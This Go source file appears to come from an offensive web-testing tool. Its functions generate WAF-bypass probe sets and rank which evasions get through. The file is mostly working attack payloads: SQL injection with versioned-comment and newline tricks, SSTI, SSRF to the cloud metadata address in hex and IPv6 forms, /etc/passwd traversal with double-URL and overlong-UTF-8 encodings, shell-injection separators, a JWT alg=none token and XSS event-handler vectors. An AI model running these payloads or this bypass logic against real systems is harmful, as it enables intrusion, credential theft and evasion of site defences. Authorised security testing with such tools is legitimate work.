package payload

import (
	"fmt"
	"net/http"
	"sort"
	"strings"
	"unicode/utf8"
)

// DifferentialProbe defines one controlled oracle input used to map WAF/filter boundaries.
type DifferentialProbe struct {
	ID          string            `json:"id"`
	Label       string            `json:"label"`
	Layer       string            `json:"layer"` // baseline|atomic_char|tag_structure|quote_escape|event_handler|encoding|transport|header_override|custom|adaptive_bypass
	Method      string            `json:"method"`
	ParamIn     string            `json:"param_in"` // query|form|json|multipart|hpp|cookie|path_param|xml|header
	Framing     string            `json:"framing,omitempty"`
	Payload     string            `json:"payload"`
	ContentType string            `json:"content_type,omitempty"`
	Headers     map[string]string `json:"headers,omitempty"`
	TokenTested string            `json:"token_tested,omitempty"`
	ReplayHint  string            `json:"replay_hint,omitempty"`
}

// ProbeResult captures the observed HTTP response characteristics for one DifferentialProbe.
type ProbeResult struct {
	Probe         DifferentialProbe `json:"probe"`
	StatusCode    int               `json:"status_code"`
	BodyLen       int               `json:"body_len"`
	ReflectedRaw  bool              `json:"reflected_raw"`
	ReflectedHTML bool              `json:"reflected_html"`
	BlockedByWAF  bool              `json:"blocked_by_waf"`
	WAFVendor     string            `json:"waf_vendor,omitempty"`
	BodySnippet   string            `json:"body_snippet,omitempty"`
}

// BypassCandidate records a validated or accepted differential bypass layer discovered during probing.
type BypassCandidate struct {
	Technique   string `json:"technique"`
	Layer       string `json:"layer"`
	TokenTested string `json:"token_tested,omitempty"`
	StatusCode  int    `json:"status_code"`
	ParamIn     string `json:"param_in,omitempty"`
	Framing     string `json:"framing,omitempty"`
	Encoding    string `json:"encoding,omitempty"`
	ContentType string `json:"content_type,omitempty"`
	HeaderTrick string `json:"header_trick,omitempty"`
	ReplayHint  string `json:"replay_hint,omitempty"`
	Reflected   bool   `json:"reflected,omitempty"`
}

// BypassOracleReport summarizes which tokens/layers were blocked vs accepted and recommends next steps.
type BypassOracleReport struct {
	DetectedWAF           string              `json:"detected_waf,omitempty"`
	BlockedTokens         []string            `json:"blocked_tokens,omitempty"`
	SurvivingTokens       []string            `json:"surviving_tokens,omitempty"`
	SurvivingChars        string              `json:"surviving_chars,omitempty"`
	SurvivingFramings     []string            `json:"surviving_framings,omitempty"`
	BypassDiscovered      bool                `json:"bypass_discovered"`
	WinningTechnique      string              `json:"winning_technique,omitempty"`
	WinningEncoding       string              `json:"winning_encoding,omitempty"`
	WinningContentType    string              `json:"winning_content_type,omitempty"`
	WinningHeaderTrick    string              `json:"winning_header_trick,omitempty"`
	WinningProbe          *ProbeResult        `json:"winning_probe,omitempty"`
	WinningBypasses       []BypassCandidate   `json:"winning_bypasses,omitempty"`
	RecommendedTransforms []string            `json:"recommended_transforms,omitempty"`
	RecommendedPayloads   []AdaptiveCandidate `json:"recommended_payloads,omitempty"`
	Summary               string              `json:"summary"`
}

// BuildAtomicConstraintProbes generates a minimal, domain-agnostic atomic character &
// HTTP framing profiler grid. Instead of guessing static attack strings, it measures:
//  1. Which individual delimiters survive unblocked and unescaped (", ', <, >, (, ), `, {, }, ;, /, $, \)
//  2. Which HTTP transport framings the endpoint accepts without WAF rejection (form, json, multipart, hpp, cookie, path_param, xml, method override)
func BuildAtomicConstraintProbes(baseValue, nonce string) []DifferentialProbe {
	nonce = resolveNonce(nonce)
	base := strings.TrimSpace(baseValue)
	if base == "" {
		base = "1"
	}
	probes := []DifferentialProbe{
		{ID: "base", Label: "Baseline clean canary", Layer: "baseline", Method: "GET", ParamIn: "query", Payload: "axbase_" + nonce, TokenTested: "baseline"},
	}
	atomChars := []struct {
		id string
		ch string
	}{
		{"dq", `"`}, {"sq", `'`}, {"lt", `<`}, {"gt", `>`},
		{"lp", `(`}, {"rp", `)`}, {"bt", "`"}, {"lb", `{`},
		{"rb", `}`}, {"semi", `;`}, {"sl", `/`}, {"dlr", `$`}, {"bs", `\`},
	}
	for _, ac := range atomChars {
		probes = append(probes, DifferentialProbe{
			ID:          "atom_" + ac.id,
			Label:       "Atomic delimiter survival (" + ac.ch + ")",
			Layer:       "atomic_char",
			Method:      "GET",
			ParamIn:     "query",
			Framing:     "query",
			Payload:     "ax" + ac.ch + nonce,
			TokenTested: ac.ch,
		})
	}
	// Transport & parser framing checks with a harmless bracket canary
	frameProbeVal := "ax<" + nonce + ">"
	probes = append(probes,
		DifferentialProbe{ID: "frame_form", Label: "POST form-urlencoded transport", Layer: "transport", Method: "POST", ParamIn: "form", Framing: "form", Payload: frameProbeVal, ContentType: "application/x-www-form-urlencoded", TokenTested: "POST_form", ReplayHint: "Send parameter inside POST application/x-www-form-urlencoded body"},
		DifferentialProbe{ID: "frame_json", Label: "POST JSON body transport", Layer: "transport", Method: "POST", ParamIn: "json", Framing: "json", Payload: frameProbeVal, ContentType: "application/json", TokenTested: "POST_json", ReplayHint: "Send parameter inside JSON body"},
		DifferentialProbe{ID: "frame_multipart", Label: "POST multipart/form-data transport", Layer: "transport", Method: "POST", ParamIn: "multipart", Framing: "multipart", Payload: frameProbeVal, ContentType: "multipart/form-data", TokenTested: "POST_multipart", ReplayHint: "Send parameter as multipart/form-data field"},
		DifferentialProbe{ID: "frame_hpp", Label: "HTTP Parameter Pollution duplicate query key", Layer: "transport", Method: "GET", ParamIn: "hpp", Framing: "hpp", Payload: frameProbeVal, TokenTested: "HPP_duplicate", ReplayHint: "Duplicate parameter (?p=base&p=PAYLOAD)"},
		DifferentialProbe{ID: "frame_cookie", Label: "Cookie carrier fallback", Layer: "transport", Method: "GET", ParamIn: "cookie", Framing: "cookie", Payload: frameProbeVal, TokenTested: "Cookie_carrier", ReplayHint: "Pass parameter inside Cookie header (for $_REQUEST/Cookie fallback backends)"},
		DifferentialProbe{ID: "frame_path_semi", Label: "Servlet/Spring path parameter normalization", Layer: "transport", Method: "GET", ParamIn: "path_param", Framing: "path_param", Payload: base + ";v=" + nonce, TokenTested: "path_semicolon", ReplayHint: "Append ;param=val path segment"},
		DifferentialProbe{ID: "frame_xml", Label: "XML request body carrier", Layer: "transport", Method: "POST", ParamIn: "xml", Framing: "xml", Payload: "ax_" + nonce, ContentType: "application/xml", TokenTested: "POST_xml", ReplayHint: "Submit payload wrapped in XML element"},
		DifferentialProbe{ID: "frame_method_override", Label: "X-HTTP-Method-Override PUT", Layer: "header_override", Method: "POST", ParamIn: "form", Framing: "form", Payload: frameProbeVal, ContentType: "application/x-www-form-urlencoded", Headers: map[string]string{"X-HTTP-Method-Override": "PUT"}, TokenTested: "X-HTTP-Method-Override", ReplayHint: "POST with X-HTTP-Method-Override: PUT"},
	)
	return probes
}

// SelectAdaptiveTransformTracks dynamically builds ordered encoding pipelines from
// observed blocked tokens, surviving delimiters, and vulnerability class instead of
// cycling a fixed static array.
func SelectAdaptiveTransformTracks(blockedTokens []string, survivingChars string, vulnClass string) [][]string {
	blocked := map[string]bool{}
	for _, bt := range blockedTokens {
		blocked[strings.ToLower(strings.TrimSpace(bt))] = true
	}
	cls := strings.ToLower(strings.TrimSpace(vulnClass))
	hasSurv := func(ch string) bool {
		return survivingChars == "" || strings.Contains(survivingChars, ch)
	}

	var tracks [][]string
	addTrack := func(seq ...string) {
		if len(seq) == 0 {
			return
		}
		key := strings.Join(seq, "|")
		for _, ex := range tracks {
			if strings.Join(ex, "|") == key {
				return
			}
		}
		tracks = append(tracks, seq)
	}

	// Class & block-driven prioritization
	switch cls {
	case "sqli":
		addTrack("sql_versioned")
		addTrack("whitespace_tab_nl")
		if blocked["'"] || blocked[`"`] || !hasSurv("'") {
			addTrack("sql_hex")
			addTrack("sql_char")
		}
		addTrack("chunked_comment")
		addTrack("json_unicode")
		addTrack("double_url")
	case "traversal", "lfi", "path_traversal":
		addTrack("path_semicolon")
		addTrack("double_url")
		addTrack("overlong_utf8")
		addTrack("url_full_hex")
	case "cmdi", "rce":
		addTrack("whitespace_tab_nl")
		addTrack("double_url")
		addTrack("url_full_hex")
		addTrack("case_alt")
	case "xxe":
		addTrack("utf16be_bom")
		addTrack("xml_entity_hex")
		addTrack("double_url")
	default:
		if blocked["<script>"] || blocked["<"] || !hasSurv("<") {
			addTrack("json_unicode")
			addTrack("double_url")
			addTrack("html_entity")
			addTrack("html_entity_dec")
		}
		if blocked["("] || blocked[")"] || !hasSurv("(") {
			addTrack("js_unicode")
			addTrack("js_fromcharcode")
			addTrack("js_octal")
		}
		if blocked[`"`] || blocked[`'`] || !hasSurv(`"`) {
			addTrack("css_hex")
			addTrack("url_full_hex")
		}
		addTrack("double_url")
		addTrack("url", "case_alt")
		addTrack("unicode_fullwidth")
		addTrack("tab_split")
		addTrack("oversize_json_pad")
		addTrack("url_case_mix")
	}
	return tracks
}

// BuildDifferentialProbeSet generates a compact, non-destructive token-isolating probe grid
// to discover exact WAF/sanitizer/method/parser rules across Web, API, and Cloud contexts.
func BuildDifferentialProbeSet(domain, vulnClass, baseValue, nonce string) []DifferentialProbe {
	cls := strings.ToLower(strings.TrimSpace(vulnClass))
	dom := strings.ToLower(strings.TrimSpace(domain))
	nonce = resolveNonce(nonce)
	base := strings.TrimSpace(baseValue)
	if base == "" {
		base = "1"
	}

	switch cls {
	case "sqli":
		return []DifferentialProbe{
			{ID: "base", Label: "Baseline clean value", Layer: "baseline", Method: "GET", ParamIn: "query", Payload: base, TokenTested: "baseline"},
			{ID: "sq_only", Label: "Single quote syntax probe", Layer: "quote_escape", Method: "GET", ParamIn: "query", Payload: base + "'", TokenTested: "'"},
			{ID: "bool_plain", Label: "Plain SQL boolean AND 1=1", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: base + "' AND 1=1-- ", TokenTested: "AND 1=1"},
			{ID: "mysql_ver", Label: "MySQL versioned comment split", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: base + "'/*!50000OR*/1=1#", TokenTested: "/*!50000OR*/"},
			{ID: "newline_ws", Label: "Newline comment whitespace swap", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: base + "'%0aOR%0a1=1--%20", TokenTested: "%0aOR%0a"},
			{ID: "post_form", Label: "POST form-urlencoded SQLi probe", Layer: "transport", Method: "POST", ParamIn: "form", Payload: base + "'/*!50000OR*/1=1#", ContentType: "application/x-www-form-urlencoded", TokenTested: "POST_form"},
			{ID: "post_json", Label: "JSON Unicode escaped SQLi probe", Layer: "transport", Method: "POST", ParamIn: "json", Payload: TransformWebPayload(base+"' OR 1=1-- ", "json_unicode"), ContentType: "application/json", TokenTested: "json_unicode"},
		}
	case "ssti":
		a, b := deriveArithmeticFactors(nonce)
		expr := fmt.Sprintf("%d*%d", a, b)
		return []DifferentialProbe{
			{ID: "base", Label: "Baseline clean value", Layer: "baseline", Method: "GET", ParamIn: "query", Payload: "test_" + nonce, TokenTested: "baseline"},
			{ID: "curly", Label: "Jinja/Twig double braces", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: "{{" + expr + "}}", TokenTested: "{{}}"},
			{ID: "dollar", Label: "EL/Freemarker ${...}", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: "${" + expr + "}", TokenTested: "${}"},
			{ID: "erb", Label: "ERB/EJS <%= ... %>", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: "<%= " + expr + " %>", TokenTested: "<%=%>"},
			{ID: "post_form", Label: "POST form SSTI probe", Layer: "transport", Method: "POST", ParamIn: "form", Payload: "{{" + expr + "}}", ContentType: "application/x-www-form-urlencoded", TokenTested: "POST_form"},
		}
	case "ssrf", "cloud_metadata", "cloud":
		return []DifferentialProbe{
			{ID: "base", Label: "Trusted-domain control", Layer: "baseline", Method: "GET", ParamIn: "query", Payload: "https://example.com/" + nonce, TokenTested: "baseline"},
			{ID: "imds_plain", Label: "Plain IMDS IPv4", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: "http://169.254.169.254/latest/meta-data/", TokenTested: "169.254.169.254"},
			{ID: "imds_hex", Label: "Hex IPv4 IMDS", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: "http://0xa9fea9fe/latest/meta-data/", TokenTested: "0xa9fea9fe"},
			{ID: "imds_v6", Label: "IPv6-mapped IMDS", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: "http://[::ffff:169.254.169.254]/latest/meta-data/", TokenTested: "[::ffff:169.254.169.254]"},
			{ID: "loopback_short", Label: "Short loopback 127.1", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: "http://127.1/" + nonce, TokenTested: "127.1"},
		}
	case "traversal", "lfi", "path_traversal":
		return []DifferentialProbe{
			{ID: "base", Label: "Baseline filename", Layer: "baseline", Method: "GET", ParamIn: "query", Payload: "index.html", TokenTested: "baseline"},
			{ID: "dotdot_plain", Label: "Plain ../ traversal", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: "../../etc/passwd", TokenTested: "../"},
			{ID: "dotdot_semicolon", Label: "Servlet ..;/ normalization bypass", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: "..;/..;/etc/passwd", TokenTested: "path_semicolon"},
			{ID: "double_dot_strip", Label: "Non-recursive filter ....// bypass", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: "....//....//etc/passwd", TokenTested: "....//"},
			{ID: "double_url_dot", Label: "Double URL encoded %252e%252e%252f", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: "%252e%252e%252f%252e%252e%252fetc/passwd", TokenTested: "double_url"},
			{ID: "overlong_utf8_dot", Label: "Overlong UTF-8 /%c0%af", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: TransformWebPayload("/etc/passwd", "overlong_utf8"), TokenTested: "overlong_utf8"},
		}
	case "cmdi", "rce":
		return []DifferentialProbe{
			{ID: "base", Label: "Baseline alphanumeric value", Layer: "baseline", Method: "GET", ParamIn: "query", Payload: base, TokenTested: "baseline"},
			{ID: "semi_id", Label: "Semicolon separator", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: base + ";echo " + nonce, TokenTested: ";"},
			{ID: "pipe_id", Label: "Pipe separator", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: base + "|echo " + nonce, TokenTested: "|"},
			{ID: "subshell_id", Label: "Subshell $() separator", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: base + "$(echo " + nonce + ")", TokenTested: "$()"},
			{ID: "ifs_spaceless", Label: "Spaceless ${IFS} injection", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: base + ";echo${IFS}" + nonce, TokenTested: "${IFS}"},
			{ID: "quote_split_kw", Label: "Shell quote-split keyword", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: base + ";e'c'h'o'${IFS}" + nonce, TokenTested: "quote_split"},
			{ID: "post_json_cmd", Label: "POST JSON body separator", Layer: "transport", Method: "POST", ParamIn: "json", Payload: base + "|echo${IFS}" + nonce, ContentType: "application/json", TokenTested: "POST_json"},
		}
	case "graphql":
		return []DifferentialProbe{
			{ID: "base", Label: "Typename minimal query", Layer: "baseline", Method: "POST", ParamIn: "json", ContentType: "application/json", Payload: `{"query":"{__typename}"}`, TokenTested: "baseline"},
			{ID: "introspect", Label: "Standard __schema introspection", Layer: "tag_structure", Method: "POST", ParamIn: "json", ContentType: "application/json", Payload: `{"query":"{__schema{types{name}}}"}`, TokenTested: "__schema"},
			{ID: "alias_batch", Label: "Aliased multi-op batch query", Layer: "encoding", Method: "POST", ParamIn: "json", ContentType: "application/json", Payload: `{"query":"query{a1:__typename a2:__typename}"}`, TokenTested: "alias_batch"},
			{ID: "get_query", Label: "HTTP GET GraphQL bypass", Layer: "transport", Method: "GET", ParamIn: "query", Payload: `{__schema{types{name}}}`, TokenTested: "GET_query"},
			{ID: "form_graphql", Label: "Form-urlencoded GraphQL bypass", Layer: "transport", Method: "POST", ParamIn: "form", ContentType: "application/x-www-form-urlencoded", Payload: `{__typename}`, TokenTested: "POST_form"},
		}
	case "jwt":
		return []DifferentialProbe{
			{ID: "base", Label: "Standard Bearer control", Layer: "baseline", Method: "GET", ParamIn: "header", Payload: base, TokenTested: "baseline"},
			{ID: "alg_none", Label: "Unsecured JWT alg=none header", Layer: "encoding", Method: "GET", ParamIn: "header", Payload: "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIn0.", TokenTested: "alg_none"},
			{ID: "kid_devnull", Label: "JWT kid path traversal probe", Layer: "encoding", Method: "GET", ParamIn: "header", Payload: `../../../dev/null`, TokenTested: "kid_traversal"},
		}
	case "auth_bypass", "api":
		if dom == "api" || cls == "auth_bypass" {
			return []DifferentialProbe{
				{ID: "base", Label: "Standard GET request", Layer: "baseline", Method: "GET", ParamIn: "query", Payload: base, TokenTested: "baseline"},
				{ID: "semicolon_path", Label: "Servlet semicolon path param", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: base + ";v=1", TokenTested: ";v=1"},
				{ID: "method_override", Label: "X-HTTP-Method-Override PUT", Layer: "header_override", Method: "POST", ParamIn: "query", Payload: base, Headers: map[string]string{"X-HTTP-Method-Override": "PUT"}, TokenTested: "X-HTTP-Method-Override"},
				{ID: "problem_json", Label: "Alternate JSON Content-Type", Layer: "transport", Method: "POST", ParamIn: "json", Payload: base, ContentType: "application/problem+json", TokenTested: "application/problem+json"},
				{ID: "xff_local", Label: "X-Forwarded-For 127.0.0.1", Layer: "header_override", Method: "GET", ParamIn: "query", Payload: base, Headers: map[string]string{"X-Forwarded-For": "127.0.0.1"}, TokenTested: "X-Forwarded-For"},
			}
		}
	}

	// Default / XSS differential oracle: isolates quote breakout -> benign tag -> script -> onload/onerror -> alternative events -> transport pivot.
	return []DifferentialProbe{
		{ID: "base", Label: "Plain canary reflection", Layer: "baseline", Method: "GET", ParamIn: "query", Payload: "axcanary_" + nonce, TokenTested: "baseline"},
		{ID: "quote_only", Label: "Attribute quote breakout only", Layer: "quote_escape", Method: "GET", ParamIn: "query", Payload: `"axq_` + nonce + `"`, TokenTested: `"`},
		{ID: "benign_tag", Label: "Quote + harmless HTML tag", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: `"><b id="b_` + nonce + `">x</b>`, TokenTested: `<b>`},
		{ID: "script_kw", Label: "Blocked keyword oracle (<script>)", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: `"><script>` + nonce + `</script>`, TokenTested: `<script>`},
		{ID: "onerror_kw", Label: "Blocked attribute oracle (onerror=)", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: `"><img src=x onerror=confirm('` + nonce + `')>`, TokenTested: `onerror=`},
		{ID: "ontoggle_alt", Label: "Alternative event (<details ontoggle>)", Layer: "event_handler", Method: "GET", ParamIn: "query", Payload: `"><details open ontoggle="top['con'+'firm']('` + nonce + `')">`, TokenTested: `ontoggle=`},
		{ID: "onfocus_alt", Label: "Alternative event (<input autofocus onfocus>)", Layer: "event_handler", Method: "GET", ParamIn: "query", Payload: `"><input autofocus onfocus="document.title='` + nonce + `'">`, TokenTested: `onfocus=`},
		{ID: "onbegin_svg", Label: "Alternative event (<svg><animate onbegin>)", Layer: "event_handler", Method: "GET", ParamIn: "query", Payload: `"><svg><animate onbegin="document.title='` + nonce + `'" attributeName=x dur=1s>`, TokenTested: `onbegin=`},
		{ID: "popover_alt", Label: "HTML5 popover onbeforetoggle", Layer: "event_handler", Method: "GET", ParamIn: "query", Payload: `<button popovertarget=x_` + nonce + `>x</button><div popover id=x_` + nonce + ` onbeforetoggle="document.title='` + nonce + `'">`, TokenTested: `onbeforetoggle=`},
		{ID: "post_form_alt", Label: "POST form body transport move", Layer: "transport", Method: "POST", ParamIn: "form", Payload: `"><details open ontoggle="document.title='` + nonce + `'">`, ContentType: "application/x-www-form-urlencoded", TokenTested: `POST_form`},
		{ID: "post_json_esc", Label: "POST JSON unicode escape", Layer: "encoding", Method: "POST", ParamIn: "json", Payload: TransformWebPayload(`"><details open ontoggle="document.title='`+nonce+`'">`, "json_unicode"), ContentType: "application/json", TokenTested: `json_unicode`},
		{ID: "dbl_url_tag", Label: "Double URL encoded angle breakout", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: TransformWebPayload(`"><svg/onload=confirm(1)>`, "double_url"), TokenTested: `double_url`},
	}
}

// IsLikelyWAFBlock returns true when HTTP status/body resembles an edge WAF or proxy block page.
func IsLikelyWAFBlock(statusCode int, body string) bool {
	if statusCode == http.StatusForbidden || statusCode == http.StatusNotAcceptable || statusCode == http.StatusTooManyRequests || statusCode == 418 || statusCode == 444 || statusCode == 499 {
		return true
	}
	low := strings.ToLower(body)
	for _, sig := range []string{"zugriff verweigert", "access denied", "request blocked", "attention required", "mod_security", "not acceptable", "incapsula", "cloudflare"} {
		if strings.Contains(low, sig) && statusCode >= 400 {
			return true
		}
	}
	return false
}

// AnalyzeBypassResponses inspects differential probe results to pinpoint blocked vs surviving tokens,
// infer whether a filter/WAF bypass was found, and synthesize follow-up adaptive payloads.
func AnalyzeBypassResponses(domain, vulnClass string, baseline ProbeResult, probes []ProbeResult, cspHeader string) BypassOracleReport {
	rep := BypassOracleReport{
		DetectedWAF: baseline.WAFVendor,
	}
	blockedSeen := map[string]bool{}
	survivingSeen := map[string]bool{}
	survCharSeen := map[rune]bool{}
	var survCharBuf strings.Builder
	framingSeen := map[string]bool{}
	var survFramings []string
	var seedPayloads []string
	seedSeen := map[string]bool{}

	type rankedWin struct {
		score int
		pr    ProbeResult
		cand  BypassCandidate
	}
	var rankedWins []rankedWin
	winSeen := map[string]bool{}

	for _, pr := range probes {
		if pr.WAFVendor != "" && rep.DetectedWAF == "" {
			rep.DetectedWAF = pr.WAFVendor
		}
		tok := strings.TrimSpace(pr.Probe.TokenTested)
		if tok == "" || pr.Probe.Layer == "baseline" {
			continue
		}
		blocked := pr.BlockedByWAF || IsLikelyWAFBlock(pr.StatusCode, pr.BodySnippet)
		if blocked {
			if !blockedSeen[tok] {
				blockedSeen[tok] = true
				rep.BlockedTokens = append(rep.BlockedTokens, tok)
			}
			continue
		}
		if pr.StatusCode > 0 && pr.StatusCode < 400 {
			if !survivingSeen[tok] {
				survivingSeen[tok] = true
				rep.SurvivingTokens = append(rep.SurvivingTokens, tok)
			}
			// Classify surviving atomic single-character delimiters separately from transport framings
			// so framing labels like "POST_form" never pollute character-survival filtering.
			if pr.Probe.Layer == "atomic_char" || utf8.RuneCountInString(tok) == 1 {
				r, _ := utf8.DecodeRuneInString(tok)
				if r != utf8.RuneError && !survCharSeen[r] {
					survCharSeen[r] = true
					survCharBuf.WriteRune(r)
				}
			}
			if pr.Probe.Layer == "transport" || pr.Probe.Layer == "header_override" {
				fr := strings.ToLower(strings.TrimSpace(pr.Probe.Framing))
				if fr == "" {
					fr = strings.ToLower(strings.TrimSpace(pr.Probe.ParamIn))
				}
				if fr != "" && !framingSeen[fr] {
					framingSeen[fr] = true
					survFramings = append(survFramings, fr)
				}
			}
			if pr.Probe.Payload != "" && pr.Probe.Layer != "atomic_char" && !seedSeen[pr.Probe.Payload] {
				seedSeen[pr.Probe.Payload] = true
				seedPayloads = append(seedPayloads, pr.Probe.Payload)
			}
			// Check if an alternative/adaptive layer/evasion probe passed where naive tokens fail or survived cleanly.
			isAlternative := pr.Probe.Layer == "event_handler" || pr.Probe.Layer == "encoding" || pr.Probe.Layer == "transport" || pr.Probe.Layer == "header_override" || pr.Probe.Layer == "adaptive_bypass" || pr.Probe.Layer == "custom"
			if isAlternative && (pr.ReflectedRaw || !pr.BlockedByWAF) {
				tech := fmt.Sprintf("%s:%s", pr.Probe.Layer, pr.Probe.ID)
				if !winSeen[tech] {
					winSeen[tech] = true
					hdrTrick := ""
					for hk, hv := range pr.Probe.Headers {
						hdrTrick = fmt.Sprintf("%s: %s", hk, hv)
						break
					}
					enc := ""
					if pr.Probe.Layer == "encoding" {
						enc = pr.Probe.TokenTested
					}
					framing := pr.Probe.Framing
					if framing == "" {
						framing = pr.Probe.ParamIn
					}
					score := 10
					if pr.ReflectedRaw {
						score += 40
					}
					if pr.ReflectedHTML {
						score += 15
					}
					if pr.Probe.Layer == "event_handler" || pr.Probe.Layer == "custom" {
						score += 20
					} else if pr.Probe.Layer == "encoding" || pr.Probe.Layer == "transport" {
						score += 12
					}
					rankedWins = append(rankedWins, rankedWin{
						score: score,
						pr:    pr,
						cand: BypassCandidate{
							Technique:   tech,
							Layer:       pr.Probe.Layer,
							TokenTested: tok,
							StatusCode:  pr.StatusCode,
							ParamIn:     pr.Probe.ParamIn,
							Framing:     framing,
							Encoding:    enc,
							ContentType: pr.Probe.ContentType,
							HeaderTrick: hdrTrick,
							ReplayHint:  pr.Probe.ReplayHint,
							Reflected:   pr.ReflectedRaw,
						},
					})
				}
			}
		}
	}
	if len(rankedWins) > 0 {
		sort.SliceStable(rankedWins, func(i, j int) bool {
			return rankedWins[i].score > rankedWins[j].score
		})
		top := rankedWins[0]
		cp := top.pr
		rep.BypassDiscovered = true
		rep.WinningProbe = &cp
		rep.WinningTechnique = top.cand.Technique
		rep.WinningContentType = top.cand.ContentType
		rep.WinningEncoding = top.cand.Encoding
		rep.WinningHeaderTrick = top.cand.HeaderTrick
		for _, rw := range rankedWins {
			rep.WinningBypasses = append(rep.WinningBypasses, rw.cand)
		}
	}

	rep.SurvivingChars = survCharBuf.String()
	rep.SurvivingFramings = survFramings

	// Derive recommended encoding transforms dynamically from observed blocked/surviving tokens
	for _, seq := range SelectAdaptiveTransformTracks(rep.BlockedTokens, rep.SurvivingChars, vulnClass) {
		if len(seq) > 0 {
			rep.RecommendedTransforms = append(rep.RecommendedTransforms, strings.Join(seq, "->"))
		}
		if len(rep.RecommendedTransforms) >= 6 {
			break
		}
	}

	wafArg := rep.DetectedWAF
	if wafArg == "" && len(rep.BlockedTokens) > 0 {
		wafArg = "generic"
	}
	spec := AdaptiveSpec{
		VulnClass:         vulnClass,
		WAFVendor:         wafArg,
		CSPHeader:         cspHeader,
		SurvivingChars:    rep.SurvivingChars,
		SurvivingFramings: rep.SurvivingFramings,
		BlockedTokens:     rep.BlockedTokens,
	}
	baseCands := SynthesizeAdaptivePayloads(spec)
	for i, c := range baseCands {
		if i >= 6 {
			break
		}
		if !seedSeen[c.Payload] {
			seedSeen[c.Payload] = true
			seedPayloads = append(seedPayloads, c.Payload)
		}
	}
	mutatedCands := MutateForConstraints(seedPayloads, spec)
	recSeen := map[string]bool{}
	for _, c := range baseCands {
		if !recSeen[c.Payload] {
			recSeen[c.Payload] = true
			rep.RecommendedPayloads = append(rep.RecommendedPayloads, c)
		}
	}
	for _, c := range mutatedCands {
		if !recSeen[c.Payload] {
			recSeen[c.Payload] = true
			rep.RecommendedPayloads = append(rep.RecommendedPayloads, c)
		}
	}
	sort.SliceStable(rep.RecommendedPayloads, func(i, j int) bool {
		if rep.RecommendedPayloads[i].ConstraintsMet != rep.RecommendedPayloads[j].ConstraintsMet {
			return rep.RecommendedPayloads[i].ConstraintsMet
		}
		return false
	})

	switch {
	case rep.BypassDiscovered && rep.WinningProbe != nil:
		rep.Summary = fmt.Sprintf(
			"Bypass oracle found passing vector via %s (HTTP %d, token=%s); blocked=[%s], surviving=[%s]",
			rep.WinningTechnique, rep.WinningProbe.StatusCode, rep.WinningProbe.Probe.TokenTested,
			strings.Join(rep.BlockedTokens, ", "), strings.Join(rep.SurvivingTokens, ", "),
		)
	case len(rep.BlockedTokens) > 0:
		rep.Summary = fmt.Sprintf(
			"Target %s blocked=[%s] (WAF=%s) while surviving=[%s]; pivot to transport/encoding/event-handler alternatives",
			domain, strings.Join(rep.BlockedTokens, ", "), wafArg, strings.Join(rep.SurvivingTokens, ", "),
		)
	default:
		rep.Summary = fmt.Sprintf("Differential probe completed (%d probes, %d surviving tokens)", len(probes), len(rep.SurvivingTokens))
	}
	return rep
}
